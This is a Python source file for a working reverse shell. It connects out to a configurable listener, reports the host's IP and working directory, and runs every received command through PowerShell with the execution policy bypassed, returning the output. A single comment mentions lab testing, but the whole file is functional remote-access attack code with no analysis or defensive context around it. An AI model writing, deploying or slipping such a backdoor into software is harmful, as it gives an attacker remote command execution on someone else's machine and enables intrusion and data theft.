import os
import socket
import subprocess

HOST = "127.0.0.1"  # Replace with your listener IP in lab testing
PORT = 1000


def get_local_ip() -> str:
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        probe.connect(("8.8.8.8", 80))
        return probe.getsockname()[0]
    except OSError:
        return "127.0.0.1"
    finally:
        probe.close()


def run_powershell(command: str) -> str:
    proc = subprocess.run(
        [
            "powershell.exe",
            "-NoProfile",
            "-NonInteractive",
            "-ExecutionPolicy",
            "Bypass",
            "-Command",
            command,
        ],
        cwd=os.getcwd(),
        capture_output=True,
        text=True,
        encoding="utf-8",
        errors="replace",
        timeout=30,
    )
    return (proc.stdout or "") + (proc.stderr or "")


s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((HOST, PORT))
s.sendall(f"Client connected from {get_local_ip()}\n{os.getcwd()}>".encode("utf-8"))

while True:
    data = s.recv(4096)
    if not data:
        break

    cmd = data.decode("utf-8", errors="replace").strip()
    if not cmd:
        continue

    if cmd.lower() == "exit":
        break

    # Handle directory changes directly in Python so the working directory persists
    if cmd.lower().startswith("cd "):
        target_dir = cmd[3:].strip().strip('"').strip("'")
        try:
            os.chdir(target_dir)
            output = f"Changed directory to {os.getcwd()}\n"
        except OSError as exc:
            output = f"cd error: {exc}\n"
    else:
        output = run_powershell(cmd)

    prompt = f"\n{os.getcwd()}>"
    s.sendall((output + prompt).encode("utf-8"))

s.close()